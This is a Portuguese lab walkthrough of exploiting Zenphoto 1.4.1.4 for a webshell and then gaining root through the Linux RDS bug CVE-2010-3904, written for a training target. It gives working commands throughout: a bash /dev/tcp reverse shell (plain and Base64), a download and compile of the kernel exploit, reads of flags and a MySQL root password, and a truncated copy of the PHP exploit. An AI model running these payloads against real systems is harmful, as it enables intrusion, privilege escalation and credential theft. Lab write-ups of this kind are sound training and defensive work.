---
tags:
  - offsec
  - zenphoto
  - rce
  - reverse-shell
  - linux-kernel
  - privilege-escalation
alvo: 192.168.135.41
servico: Apache 2.2.14 / Zenphoto 1.4.1.4
cve:
  - CVE-2010-3904
nivel: intermediario
status: concluido
data: 2026-07-13
---

# Zenphoto 1.4.1.4 RCE + Linux RDS — 192.168.135.41

## Como usar este documento

Este documento preserva a investigação real e deve ser lido em ordem. Cada fase segue a sequência **observação → hipótese → teste → resultado → decisão → próximo passo**. Os comandos e outputs abaixo foram efetivamente obtidos no laboratório; quando uma saída foi reduzida, isso é declarado explicitamente.

> [!warning] Escopo
> Os procedimentos são destinados ao laboratório autorizado `192.168.135.41`. O RCE grava código PHP no alvo e o exploit de kernel altera memória do kernel temporariamente; não os execute fora de um ambiente autorizado e descartável.

## Índice

- [Pré-requisitos](#pré-requisitos)
- [Como pensar](#como-pensar)
- [Fase 1 — Conectividade e enumeração TCP](#fase-1--conectividade-e-enumeração-tcp)
- [Fase 2 — Descoberta do Zenphoto](#fase-2--descoberta-do-zenphoto)
- [Fase 3 — Confirmação da versão e busca do exploit](#fase-3--confirmação-da-versão-e-busca-do-exploit)
- [Fase 4 — RCE e acesso inicial](#fase-4--rce-e-acesso-inicial)
- [Fase 5 — Reverse shell](#fase-5--reverse-shell)
- [Fase 6 — Enumeração local](#fase-6--enumeração-local)
- [Fase 7 — Escalada com CVE-2010-3904](#fase-7--escalada-com-cve-2010-3904)
- [Fase 8 — Provas e dados sensíveis](#fase-8--provas-e-dados-sensíveis)
- [Tentativas e troubleshooting](#tentativas-e-troubleshooting)
- [Causa-raiz e correções](#causa-raiz-e-correções)
- [Cadeia de exploração](#cadeia-de-exploração)
- [Glossário](#glossário)
- [Checklist final](#checklist-final)
- [Apêndice A — Exploit Zenphoto executado](#apêndice-a--exploit-zenphoto-executado)
- [Apêndice B — Exploit RDS executado](#apêndice-b--exploit-rds-executado)
- [Auditoria obrigatória](#auditoria-obrigatória)

## Pré-requisitos

| Item | Valor usado | Finalidade |
|---|---|---|
| IP do atacante na VPN | `192.168.45.205` | Receber a conexão reversa e servir o exploit |
| IP do alvo | `192.168.135.41` | Máquina autorizada do laboratório |
| Rota | `192.168.135.0/24 via 192.168.45.254 dev tun0` | Confirmar que o alvo é alcançado pela VPN |
| Ferramentas do atacante | Nmap 7.99, curl, Searchsploit, PHP CLI, Netcat, Python 3 | Enumeração, exploração, listener e transferência |
| Ferramentas encontradas no alvo | GCC 4.4.3, wget, nc | Compilar e executar o exploit local |

## Como pensar

```text
Alvo responde pela VPN
        ↓
Nmap encontra Apache/80
        ↓
Raiz diz “UNDER CONTRUCTION” → conteúdo real deve estar em subdiretório
        ↓
Enumeração encontra /test/ → HTML confirma Zenphoto 1.4.1.4
        ↓
Searchsploit encontra 18083.php → POST grava PHP em inc/data.php
        ↓
Cabeçalho Cmd contém comando em Base64 → RCE como www-data
        ↓
Reverse shell para 192.168.45.205:4444
        ↓
uname + símbolos + GCC confirmam pré-condições do RDS
        ↓
CVE-2010-3904 sobrescreve ponteiro em memória do kernel
        ↓
commit_creds(prepare_kernel_cred(0)) → uid=0(root)
        ↓
local.txt + proof.txt + credencial MySQL
```

Em termos simples: o primeiro bug permite transformar um arquivo legítimo do plugin em **webshell**. O segundo bug deixa um processo sem privilégios pedir ao kernel que copie dados para um endereço que deveria ser proibido. Essa escrita arbitrária é usada para desviar uma função do kernel para um pequeno payload que concede credenciais de root.

## Fase 1 — Conectividade e enumeração TCP

### 1.1 Confirmar rota e alcance

**Objetivo:** confirmar que os pacotes seguem pela VPN e que a máquina responde antes de interpretar qualquer timeout como porta filtrada.

```bash
ip -br addr
ip route
ping -c 2 -W 2 192.168.135.41
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `-br` | Mostra endereços em formato breve | Facilita localizar `tun0` e o IP de retorno |
| `-c 2` | Envia dois pacotes ICMP | É suficiente para validar alcance sem tráfego desnecessário |
| `-W 2` | Espera até dois segundos por resposta | Evita bloquear a investigação em caso de perda |

Saída obtida:

```text
tun0             UNKNOWN        192.168.45.205/24 fe80::c6da:2e45:1dc2:94f7/64
192.168.135.0/24 via 192.168.45.254 dev tun0
64 bytes from 192.168.135.41: icmp_seq=1 ttl=61 time=374 ms
64 bytes from 192.168.135.41: icmp_seq=2 ttl=61 time=191 ms
2 packets transmitted, 2 received, 0% packet loss
```

**O que observar:** `tun0` fornece o endereço de callback `192.168.45.205`, e a rota específica cobre a rede do alvo.

**Por quê / decisão:** com conectividade confirmada, uma varredura TCP completa passa a produzir evidência confiável.

### 1.2 Enumerar todas as portas

**Objetivo:** usar o Nmap para descobrir portas, versões, scripts padrão e pistas do sistema operacional.

```bash
nmap -Pn -n -sC -sV -O --reason -p- --min-rate 1000 192.168.135.41 -oA /root/lab_192.168.135.41/nmap_full
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `-Pn` | Não depende de descoberta de host | O ping já havia provado que o alvo estava ativo |
| `-n` | Não resolve DNS | Evita atrasos e ruído de nomes |
| `-sC` | Executa scripts NSE padrão | Coleta títulos e chaves sem exploração agressiva |
| `-sV` | Detecta versões | Relaciona serviços a possíveis vulnerabilidades |
| `-O` | Tenta identificar o sistema | Ajuda a estimar família e geração do kernel |
| `--reason` | Explica por que cada porta recebeu seu estado | Distingue resposta real de inferência |
| `-p-` | Testa as 65.535 portas TCP | Evita perder serviços em portas incomuns, como CUPS em 23 |
| `--min-rate 1000` | Solicita pelo menos mil probes por segundo | Acelera a varredura no laboratório |
| `-oA` | Salva nos três formatos do Nmap | Preserva evidência bruta reutilizável |

Saída obtida:

```text
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 5.3p1 Debian 3ubuntu7
23/tcp   open  ipp     CUPS 1.4
80/tcp   open  http    Apache httpd 2.2.14 ((Ubuntu))
3306/tcp open  mysql   MySQL (unauthorized)
```

**O que observar:** o serviço web em `80/tcp` é a superfície esperada; o conjunto Ubuntu/Apache/OpenSSH também indica uma máquina muito antiga.

**Por quê / decisão:** a descrição do laboratório aponta Zenphoto, mas o banner só mostra Apache. Era necessário enumerar o conteúdo web para localizar o CMS.

## Fase 2 — Descoberta do Zenphoto

### 2.1 Inspecionar a raiz manualmente

**Objetivo:** usar curl para ver cabeçalhos, corpo e redirecionamentos sem a interpretação visual de um navegador.

```bash
curl -iLs --max-time 20 http://192.168.135.41/
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `-i` | Inclui cabeçalhos HTTP | Revela Apache e tamanho do corpo |
| `-L` | Segue redirecionamentos | Evita parar antes da página final |
| `-s` | Remove o medidor de progresso | Mantém a evidência legível |
| `--max-time 20` | Limita o tempo total | Controla falhas de rede |

Saída obtida:

```http
HTTP/1.1 200 OK
Server: Apache/2.2.14 (Ubuntu)
Content-Length: 75

<html><body><center>
<pre>UNDER CONTRUCTION</pre>
</center>
</body></html>
```

**O que observar:** uma página de apenas 75 bytes com “UNDER CONTRUCTION” sugere placeholder, não a aplicação principal.

**Por quê / decisão:** a hipótese passou a ser que o CMS estava em um subdiretório.

### 2.2 Testar candidatos encontrados na enumeração

**Objetivo:** comparar códigos e tamanhos de respostas para caminhos comuns e descobrir conteúdo diferente do 404 padrão.

```bash
for p in zenphoto zp gallery photos albums test; do code=$(curl -sS -o /tmp/zp_body -w '%{http_code} %{size_download}' --max-time 15 "http://192.168.135.41/$p/"); printf '%-12s %s\n' "$p" "$code"; done
```

| Parâmetro/trecho | O que faz | Por que usamos aqui |
|---|---|---|
| `for p in zenphoto zp gallery photos albums test` | Percorre nomes candidatos | Testa caminhos associados a galerias e o diretório achado pela enumeração |
| `-o /tmp/zp_body` | Salva o corpo fora da tela | Permite comparar metadados sem despejar HTML |
| `-w` | Imprime código HTTP e tamanho | Um `200` com tamanho distinto é uma pista objetiva |
| `%-12s` | Alinha o nome em 12 colunas | Torna a comparação visual rápida |

Saída obtida:

```text
zenphoto     404 287
zp           404 281
gallery      404 286
photos       404 285
albums       404 285
test         200 5015
```

**O que observar:** `/test/` é o único candidato com `200` e corpo significativamente maior.

**Por quê / decisão:** essa evidência justificou abrir `http://192.168.135.41/test/` e procurar fingerprint/versionamento.

## Fase 3 — Confirmação da versão e busca do exploit

### 3.1 Ler a página e o comentário de versão

**Objetivo:** obter o HTML bruto do Zenphoto e procurar a assinatura gerada pela própria aplicação.

```bash
curl -iLs --max-time 20 http://192.168.135.41/test/
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `-iLs` | Mostra cabeçalhos, segue redirect e silencia progresso | Preserva resposta completa em um único fluxo |
| `--max-time 20` | Limita a requisição | Evita espera indefinida |
| `/test/` | Caminho retornado como `200` na fase anterior | O nome não foi presumido; foi descoberto por enumeração |

Saída obtida (trechos relevantes; saída truncada — a real é maior):

```html
HTTP/1.0 200 OK
X-Powered-By: PHP/5.3.2-1ubuntu4.10
Set-Cookie: zenphoto_auth=deleted; path=/test
<title>Gallery</title>
Powered by <a href="http://www.zenphoto.org" title="A simpler web album">...</a>
<!-- zenphoto version 1.4.1.4 [8157] (Official Build) THEME: default ... -->
```

**O que observar:** o comentário confirma Zenphoto `1.4.1.4`, build `8157`, e o cookie confirma que `/test` é a raiz lógica da instalação.

**Por quê / decisão:** uma versão exata permite buscar um exploit compatível em vez de disparar PoCs aleatórios.

### 3.2 Buscar exploit local

**Objetivo:** usar Searchsploit, o índice local do Exploit-DB, para mapear a versão confirmada a PoCs públicos. Referência: https://www.exploit-db.com/exploits/18083

```bash
searchsploit zenphoto
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `zenphoto` | Pesquisa títulos e metadados pelo produto | A tecnologia e a versão já estavam confirmadas |

Saída obtida (trecho relevante; saída truncada — a real é maior):

```text
ZenPhoto 1.4.1.4 - 'ajax_create_folder.php' Remote Code Execution | php/webapps/18083.php
```

**O que observar:** o exploit coincide exatamente com a versão e aponta para `ajax_create_folder.php`.

**Por quê / decisão:** o código foi lido antes da execução. Ele envia um POST para o plugin TinyMCE e depois usa `inc/data.php` como webshell.

### Como o argumento entra no payload

O script `18083.php` envia o campo POST `foo` para:

```text
/test/zp-core/zp-extensions/tiny_mce/plugins/ajaxfilemanager/ajax_create_folder.php
```

O valor começa com código PHP. Devido à falha de validação, esse conteúdo é gravado em `inc/data.php`. Nas requisições seguintes, o comando digitado é codificado em Base64 e enviado no cabeçalho HTTP `Cmd`. O PHP lê `$_SERVER[HTTP_CMD]`, decodifica e chama `passthru()`. O conteúdo integral do exploit realmente usado está no Apêndice A.

## Fase 4 — RCE e acesso inicial

### 4.1 Validar execução com comandos inofensivos

> [!warning] ⚠️ Alteração no alvo
> O exploit sobrescreve `inc/data.php` com uma webshell. Em produção, isso exige janela autorizada, backup/restauração e plano de limpeza.

```bash
printf 'id\nuname -a\npwd\nexit\n' | php /usr/share/exploitdb/exploits/php/webapps/18083.php 192.168.135.41 /test/
```

| Parâmetro/argumento | O que faz | Por que usamos aqui |
|---|---|---|
| `printf` | Alimenta comandos ao exploit interativo | Produz validação reproduzível e registrada |
| `id` | Mostra UID/GID | Confirma o contexto de segurança |
| `uname -a` | Mostra kernel e arquitetura | Prepara a análise de escalada |
| `pwd` | Mostra o diretório do processo | Confirma onde a webshell foi gravada |
| `192.168.135.41` | Host passado ao PoC | É o alvo autorizado |
| `/test/` | Base usada para montar os endpoints | Foi descoberta e validada nas fases anteriores |

Saída obtida:

```text
zenphoto-shell# uid=33(www-data) gid=33(www-data) groups=33(www-data)
zenphoto-shell# Linux offsecsrv 2.6.32-21-generic #32-Ubuntu SMP Fri Apr 16 08:10:02 UTC 2010 i686 GNU/Linux
zenphoto-shell# /var/www/test/zp-core/zp-extensions/tiny_mce/plugins/ajaxfilemanager/inc
```

**O que observar:** o RCE é real e executa como `www-data`; o kernel é `2.6.32-21-generic i686`.

**Por quê / decisão:** como a execução era confiável, o próximo passo foi melhorar a interatividade com reverse shell.

## Fase 5 — Reverse shell

### 5.1 Preparar o listener

**Objetivo:** usar Netcat para escutar uma conexão TCP recebida do alvo.

```bash
nc -lvnp 4444
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `-l` | Entra em modo listener | O alvo iniciará a conexão |
| `-v` | Exibe detalhes | Registra IP e porta de origem |
| `-n` | Não resolve DNS | Reduz atrasos |
| `-p 4444` | Escuta na porta 4444 | Porta livre escolhida para o laboratório |

Saída obtida:

```text
listening on [any] 4444 ...
```

### 5.2 Disparar o callback pelo cabeçalho `Cmd`

O argumento real foi `bash -c 'bash -i >& /dev/tcp/192.168.45.205/4444 0>&1'`. O primeiro Bash cria um contexto que interpreta os redirecionamentos; o segundo abre shell interativo e conecta entrada, saída e erro ao socket TCP. O script PHP espera Base64 no cabeçalho `Cmd`, por isso o valor enviado foi:

```text
YmFzaCAtYyAnYmFzaCAtaSA+JiAvZGV2L3RjcC8xOTIuMTY4LjQ1LjIwNS80NDQ0IDA+JjEn
```

**Objetivo:** usar curl para acionar a webshell já validada e obter uma sessão contínua.

```bash
curl -sS --max-time 10 -H "Cmd: YmFzaCAtYyAnYmFzaCAtaSA+JiAvZGV2L3RjcC8xOTIuMTY4LjQ1LjIwNS80NDQ0IDA+JjEn" http://192.168.135.41/test/zp-core/zp-extensions/tiny_mce/plugins/ajaxfilemanager/inc/data.php
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `-sS` | Silencia progresso, mas mantém erros | Registra timeout sem ruído |
| `--max-time 10` | Encerra curl após dez segundos | A requisição fica aberta enquanto o shell existe |
| `-H "Cmd: <Base64 real acima>"` | Define o cabeçalho consumido pela webshell | É o canal de comandos implementado pelo PoC |
| Base64 | Transporta aspas e redirecionamentos com segurança sintática | Evita quebra do valor do cabeçalho |

Saída do curl:

```text
curl: (28) Operation timed out after 10001 milliseconds with 0 bytes received
```

Saída simultânea no listener:

```text
connect to [192.168.45.205] from (UNKNOWN) [192.168.135.41] 57448
bash: no job control in this shell
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

**O que observar:** neste caso, o timeout não significa falha. A conexão recebida no listener é a verificação decisiva: o processo HTTP ficou ocupado com o shell.

**Por quê / decisão:** com sessão como `www-data`, passou-se à enumeração local orientada ao CVE indicado pelo laboratório.

## Fase 6 — Enumeração local

### 6.1 Confirmar SO, ferramentas e símbolos

**Objetivo:** validar pré-condições reais antes de executar um exploit de kernel, reduzindo risco de crash desnecessário.

```bash
id
uname -a
cat /etc/issue
command -v gcc
gcc --version | head -1
command -v wget
command -v nc
cat /proc/sys/kernel/osrelease
ls -l /proc/kallsyms /boot/System.map-$(uname -r)
grep -E 'rds_page_copy_user|prepare_kernel_cred|commit_creds' /proc/kallsyms | head
ls -la /home
ls -la /root
```

| Comando/trecho | O que faz | Por que usamos aqui |
|---|---|---|
| `id` | Confirma identidade atual | Estabelece o antes da escalada |
| `uname -a` e `/etc/issue` | Identificam kernel, arquitetura e distribuição | O CVE depende do kernel |
| `command -v` | Verifica ferramentas sem presumir PATH | Confirma compilação e transferência possíveis |
| `/proc/kallsyms` | Lista símbolos do kernel | O exploit resolve endereços por nome |
| `System.map-$(uname -r)` | Mapa alternativo da build ativa | É o fallback implementado pelo PoC |
| `grep -E` | Filtra funções relevantes | Confirma que símbolos essenciais estão visíveis |
| `ls -la /home /root` | Descobre arquivos de prova e testa acesso | Evita nomes de flag presumidos antes do `cat` |

Saída obtida (trechos relevantes; saída truncada — a real é maior):

```text
uid=33(www-data) gid=33(www-data) groups=33(www-data)
Linux offsecsrv 2.6.32-21-generic #32-Ubuntu SMP Fri Apr 16 08:10:02 UTC 2010 i686 GNU/Linux
Ubuntu 10.04.3 LTS
/usr/bin/gcc
gcc (Ubuntu 4.4.3-4ubuntu5) 4.4.3
/usr/bin/wget
/bin/nc
-rw-r--r-- 1 root root 1687378 Apr 16 2010 /boot/System.map-2.6.32-21-generic
c016dcc0 T commit_creds
c016e000 T prepare_kernel_cred
/home/local.txt
ls: cannot open directory /root: Permission denied
```

**O que observar:** kernel vulnerável da série 2.6.32, arquitetura i686, compilador presente e símbolos essenciais resolvíveis. A negação em `/root` cria uma linha de base clara.

**Por quê / decisão:** as pré-condições técnicas sustentavam o teste do exploit RDS CVE-2010-3904. Referências: https://nvd.nist.gov/vuln/detail/CVE-2010-3904 e https://www.exploit-db.com/exploits/15285

## Fase 7 — Escalada com CVE-2010-3904

### Conceito da falha RDS

RDS (*Reliable Datagram Sockets*) é uma família de sockets do kernel. Na implementação vulnerável, rotinas de envio/recebimento usavam cópias “inatomic” sem validar corretamente se o ponteiro fornecido pelo usuário apontava para espaço de usuário. É como um atendente que deveria aceitar apenas endereços de caixas postais públicas, mas aceita também o endereço do cofre interno.

O PoC abre sockets `PF_RDS`, escreve endereços arbitrários na memória do kernel e altera temporariamente dois pontos:

1. aponta `security_ops` para `default_security_ops`;
2. troca o callback `ptrace_traceme` por `getroot()`;
3. `getroot()` executa `commit_creds(prepare_kernel_cred(0))`;
4. restaura o callback original.

### 7.1 Buscar o PoC correto

**Objetivo:** usar Searchsploit para localizar o exploit público associado ao protocolo RDS. Referência: https://www.exploit-db.com/exploits/15285

```bash
searchsploit 'RDS Protocol'
```

| Argumento | O que faz | Por que usamos aqui |
|---|---|---|
| `'RDS Protocol'` | Pesquisa a frase no índice local | Distingue o bug de outros CVEs de kernel |

Saída obtida:

```text
Linux Kernel 2.6.36-rc8 - 'RDS Protocol' Local Privilege Escalation | linux/local/15285.c
```

O conteúdo integral do arquivo realmente executado está no Apêndice B.

### 7.2 Servir o código ao alvo

**Objetivo:** usar o servidor HTTP nativo do Python para disponibilizar o PoC pela interface VPN.

A primeira tentativa usou a porta `8000`:

```bash
python3 -m http.server 8000 --bind 192.168.45.205 --directory /usr/share/exploitdb/exploits/linux/local
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `-m http.server` | Inicia o servidor HTTP da biblioteca padrão | Não exige instalar software adicional |
| `8000` | Porta inicialmente escolhida | Porta comum para transferência em laboratório |
| `--bind 192.168.45.205` | Escuta somente no IP VPN | Limita a exposição |
| `--directory` | Define a raiz servida | Expõe diretamente o diretório do Exploit-DB |

Saída obtida:

```text
OSError: [Errno 98] Address already in use
```

**O que observar:** a falha era local e específica à porta, não um problema de rota ou do alvo.

O comando foi corrigido para uma porta livre:

```bash
python3 -m http.server 8888 --bind 192.168.45.205 --directory /usr/share/exploitdb/exploits/linux/local
```

| Parâmetro alterado | O que faz | Por que usamos aqui |
|---|---|---|
| `8888` | Troca apenas a porta TCP | Mantém diretório e bind validados, corrigindo a colisão |

### 7.3 Baixar, compilar e executar

> [!danger] ⚠️ Exploit de kernel
> O comando a seguir modifica memória do kernel e pode derrubar a máquina. Foi executado somente porque o alvo é um laboratório autorizado e descartável.

```bash
cd /tmp && wget -O 15285.c http://192.168.45.205:8888/15285.c && gcc 15285.c -o rds && ls -l 15285.c rds && ./rds
```

| Trecho | O que faz | Por que usamos aqui |
|---|---|---|
| `cd /tmp` | Usa diretório gravável por `www-data` | Evita depender de permissões no webroot |
| `wget -O 15285.c` | Baixa e nomeia o fonte | O alvo possuía wget |
| `&&` | Só avança se a etapa anterior funcionar | Impede compilar arquivo ausente ou executar build falha |
| `gcc 15285.c -o rds` | Compila o C para binário local | A arquitetura do alvo é i686; compilar nele evita incompatibilidade |
| `ls -l` | Verifica fonte e binário | Produz evidência antes da execução |
| `./rds` | Executa o PoC | Aciona a escrita arbitrária e o payload de credenciais |

Saída obtida (as linhas iniciais se repetiram por buffers herdados após `fork`; saída truncada — a real é maior):

```text
HTTP request sent, awaiting response... 200 OK
15285.c saved [6860/6860]
-rw-r--r-- 1 www-data www-data  6860 Jun  1 20:16 15285.c
-rwxr-xr-x 1 www-data www-data 12467 Jul 13 16:07 rds
[*] Linux kernel >= 2.6.30 RDS socket exploit
[*] Resolving kernel addresses...
 [+] Resolved security_ops to 0xc08c8c2c
 [+] Resolved default_security_ops to 0xc0773300
 [+] Resolved cap_ptrace_traceme to 0xc02f3dc0
 [+] Resolved commit_creds to 0xc016dcc0
 [+] Resolved prepare_kernel_cred to 0xc016e000
[*] Overwriting security ops...
[*] Overwriting function pointer...
[*] Triggering payload...
[*] Restoring function pointer...
```

O banner final não apareceu no fluxo não interativo. Por isso a conclusão não foi baseada na aparência do PoC; foi feita uma verificação independente:

```bash
id
```

| Comando | O que faz | Por que usamos aqui |
|---|---|---|
| `id` | Consulta UID, GID e grupos do processo atual | É evidência direta do privilégio obtido |

Saída obtida:

```text
uid=0(root) gid=0(root)
```

**O que observar:** UID e GID zero confirmam root, mesmo sem a frase `Got root!` do programa.

**Por quê / decisão:** a escalada estava validada e o acesso a `/root` podia ser testado com segurança.

## Fase 8 — Provas e dados sensíveis

### 8.1 Descobrir e ler flags

**Objetivo:** listar os diretórios antes de ler arquivos, provando como seus nomes foram descobertos.

```bash
id
whoami
hostname
ls -la /home /root
cat /home/local.txt
cat /root/proof.txt
```

| Comando | O que faz | Por que usamos aqui |
|---|---|---|
| `id` e `whoami` | Revalidam o contexto root | Liga as provas à sessão privilegiada |
| `hostname` | Identifica a máquina | Evita confundir shells simultâneas |
| `ls -la` | Revela os nomes e permissões | Satisfaz descoberta antes da leitura |
| `cat` | Lê o conteúdo | Recupera as provas do laboratório |

Saída obtida (listagem truncada — a real é maior):

```text
uid=0(root) gid=0(root)
root
offsecsrv
/home/local.txt
/root/proof.txt
local.txt: 381da21a6f29d46060175361b24ece87
proof.txt: 62091e19fe720e0e843d6bdc4ba18c19
```

### 8.2 Descobrir credenciais armazenadas

**Objetivo:** usar find para localizar configurações do CMS e comparar a credencial de aplicação com o segredo guardado pelo root.

```bash
ls -l /root/mysqlpass
find /var/www/test -maxdepth 3 -type f \( -name '*config*' -o -name '*.cfg.php' \) -ls
cat /root/mysqlpass
grep -nE "mysql|database|DB" /var/www/test/zp-data/zp-config.php | head -30
```

| Parâmetro/trecho | O que faz | Por que usamos aqui |
|---|---|---|
| `ls -l` | Confirma existência e permissão | O arquivo surgiu na listagem anterior de `/root` |
| `find /var/www/test` | Pesquisa sob a instalação confirmada | Evita presumir o nome do arquivo de configuração |
| `-maxdepth 3` | Limita a profundidade | Mantém busca focada e output curto |
| `-type f` | Retorna apenas arquivos | Elimina diretórios |
| `-name` | Filtra nomes de configuração | Localiza padrões comuns do CMS |
| `-ls` | Mostra caminho e metadados | Distingue template `.source` da configuração ativa |
| `grep -nE` | Filtra com regex e mostra linhas | Extrai apenas definições relacionadas ao banco |
| `head -30` | Limita a saída | As definições relevantes aparecem no início |

Saída obtida:

```text
-r-------- 1 root root 5 Nov  9  2011 /root/mysqlpass
/var/www/test/zp-core/zp-config.php.source
/var/www/test/zp-data/zp-config.php
hola
31:$conf['mysql_user'] = 'root';
32:$conf['mysql_pass'] = 'hola';
33:$conf['mysql_host'] = 'localhost';
34:$conf['mysql_database'] = 'zenphoto';
36:$conf['mysql_prefix'] = "zp_";
```

**O que observar:** a aplicação usa a conta MySQL `root` com senha `hola`, também armazenada em `/root/mysqlpass`. Isso amplia o impacto do RCE e mostra má separação de privilégios.

## Tentativas e troubleshooting

| Momento | Observação/erro real | Interpretação | Correção/decisão |
|---|---|---|---|
| Raiz web | `UNDER CONTRUCTION` | Placeholder, não ausência de aplicação | Enumerar subdiretórios |
| Caminhos óbvios | `zenphoto`, `zp`, `gallery`, `photos`, `albums` retornaram 404 | O CMS não usava nome convencional | Seguir o único `200`: `/test/` |
| Reverse shell | curl terminou com timeout | A webshell manteve a requisição ocupada | Validar pelo callback no Netcat; conexão chegou |
| Enumeração sudo | `sudo -n -l` exibiu apenas usage nesta versão antiga | Sintaxe/comportamento não forneceu vetor útil | Não insistir; validar o caminho RDS indicado pelo kernel |
| Servidor HTTP | porta 8000 já estava em uso | Colisão local, não falha de VPN | Reexecutar na porta 8888 |
| Exploit RDS | banner `Got root!` não apareceu | Buffer/shell não interativo tornou a apresentação inconclusiva | Executar `id`; retornou UID zero |
| Config inicial | busca em `zenphoto.cfg.php` não retornou dados | Nome presumido estava errado | `find` revelou `zp-data/zp-config.php`, então o grep funcionou |

## Causa-raiz e correções

| Vulnerabilidade | Causa-raiz | Impacto observado | Correção recomendada |
|---|---|---|---|
| Zenphoto RCE até 1.4.1.4 | Plugin Ajax File Manager aceita nome/conteúdo controlado e permite gravar PHP executável | Webshell e comandos como `www-data` | Atualizar para Zenphoto 1.4.1.5 ou superior; remover plugin legado; negar execução PHP em diretórios de upload; revisar integridade de `inc/data.php` |
| CVE-2010-3904 | RDS usa cópia para ponteiro controlado sem `access_ok()`, permitindo escrita arbitrária no kernel | Sobrescrita de callbacks e UID 0 | Atualizar kernel para versão corrigida; desabilitar/bloquear módulo e família RDS quando desnecessários; restringir carregamento de módulos |
| Credencial MySQL root na aplicação | Ausência de menor privilégio e segredo em texto claro | Comprometimento total do banco a partir do CMS | Criar usuário dedicado apenas para o schema `zenphoto`, rotacionar senha e proteger configuração |

## Cadeia de exploração

```text
192.168.135.41:80
  └─ Apache 2.2.14 / PHP 5.3.2
      └─ /test/ → Zenphoto 1.4.1.4
          └─ ajax_create_folder.php RCE (18083.php)
              └─ inc/data.php webshell
                  └─ reverse shell → www-data
                      └─ Ubuntu 10.04.3 / kernel 2.6.32-21 i686
                          └─ RDS CVE-2010-3904 (15285.c)
                              └─ uid=0(root)
                                  ├─ /home/local.txt
                                  ├─ /root/proof.txt
                                  └─ MySQL root / hola
```

## Glossário

| Termo | Explicação |
|---|---|
| Apache | Servidor HTTP que entregava o Zenphoto |
| Base64 | Codificação textual usada para transportar o comando no cabeçalho HTTP; não é criptografia |
| callback | Conexão iniciada pelo alvo de volta ao atacante |
| CMS | Sistema de gerenciamento de conteúdo; Zenphoto é um CMS de galerias |
| CVE | Identificador público padronizado de vulnerabilidade; detalhes em https://www.cve.org/ |
| Exploit-DB | Repositório público de exploits e PoCs: https://www.exploit-db.com/ |
| GCC | Compilador usado para transformar `15285.c` em binário i686 |
| GID | Identificador numérico de grupo no Linux |
| HTTP | Protocolo usado pelo Apache e pelo canal da webshell |
| i686 | Arquitetura x86 de 32 bits do alvo |
| ICMP | Protocolo usado pelo ping para validar alcance |
| kernel | Núcleo do sistema operacional, responsável por memória, processos e dispositivos |
| Netcat / nc | Utilitário de rede usado como listener TCP |
| Nmap | Scanner de rede usado para identificar portas e versões |
| NSE | Mecanismo de scripts do Nmap acionado por `-sC` |
| NVD | Base de vulnerabilidades do NIST: https://nvd.nist.gov/ |
| payload | Código/comando executado para produzir o efeito desejado |
| PF_RDS / RDS | Família/protocolo de sockets afetado pelo CVE-2010-3904 |
| PoC | Prova de conceito que demonstra uma vulnerabilidade |
| ptrace | Interface de depuração cujo callback foi desviado pelo exploit |
| RCE | Execução remota de código: comandos no alvo disparados pela rede |
| reverse shell | Shell em que o alvo inicia a conexão para o atacante |
| root | Conta administrativa de UID zero no Linux |
| socket | Endpoint de comunicação; no caso do RDS, também foi a interface até o bug do kernel |
| syscall | Chamada de sistema que cruza a fronteira entre processo e kernel |
| TCP | Protocolo de transporte usado por HTTP e pela reverse shell |
| TinyMCE | Editor web cujo plugin Ajax File Manager continha o endpoint vulnerável |
| UID | Identificador numérico de usuário no Linux |
| VPN | Túnel de rede autorizado que forneceu `tun0` |
| webshell | Código web persistente que recebe e executa comandos no servidor |

## Checklist final

- [x] Confirmar IP de VPN e rota antes do scan.
- [x] Escanear todas as portas; serviços podem estar em portas incomuns.
- [x] Comparar código HTTP e tamanho de resposta durante enumeração de diretórios.
- [x] Confirmar a versão pelo conteúdo do produto, não apenas pela descrição do laboratório.
- [x] Ler o exploit e entender onde o argumento entra antes de executá-lo.
- [x] Validar RCE primeiro com `id`, `uname -a` e `pwd`.
- [x] Preparar listener antes de disparar a reverse shell.
- [x] Tratar timeout HTTP como inconclusivo e verificar o canal de retorno.
- [x] Validar versão, arquitetura, compilador e símbolos antes de exploit de kernel.
- [x] Confirmar root com `id`, independentemente do banner do PoC.
- [x] Usar `ls` ou `find` antes de ler arquivos de prova/configuração.
- [x] Preservar erros e correções reais no relatório.

## Apêndice A — Exploit Zenphoto executado

Fonte local executada: `/usr/share/exploitdb/exploits/php/webapps/18083.php`.

```php
<?php

/*
    --------------------------------------------------------------------------
    Zenphoto <= 1.4.1.4 (ajax_create_folder.php) Remote Code Execution Exploit
    --------------------------------------------------------------------------

    author............: Egidio Romano aka EgiX
    mail..............: n0b0d13s[at]gmail[dot]com
    software link.....: http://www.zenphoto.org/

    +-------------------------------------------------------------------------+
    | This proof of concept code was written for educational purpose only.    |
    | Use it at your own risk. Author will be not responsible for any damage. |
    +-------------------------------------------------------------------------+

    [-] Vulnerability overview:

    All versions of Zenphoto from 1.2.4 to 1.4.1.4 are affected by the
    vulnerability that I reported to http://www.exploit-db.com/exploits/18075/

    [-] Disclosure timeline:

    [21/10/2011] - Vulnerability discovered
    [24/10/2011] - Issue reported to http://www.zenphoto.org/trac/ticket/2005
    [31/10/2011] - Fix released with version 1.4.1.5
    [05/11/2011] - Public disclosure

*/

error_reporting(0);
set_time_limit(0);
ini_set("default_socket_timeout", 5);

function http_send($host, $packet)
{
    if (!($sock = fsockopen($host, 80)))
        die( "\n[-] No response from {$host}:80\n");

    fwrite($sock, $packet);
    return stream_get_contents($sock);
}

print "\n+-----------------------------------------------------------+";
print "\n| Zenphoto <= 1.4.1.4 Remote Code Execution Exploit by EgiX |";
print "\n+-----------------------------------------------------------+\n";

if ($argc < 3)
{
    print "\nUsage......: php $argv[0] <host> <path>\n";
    print "\nExample....: php $argv[0] localhost /";
    print "\nExample....: php $argv[0] localhost /zenphoto/\n";
    die();
}

$host = $argv[1];
$path = $argv[2];

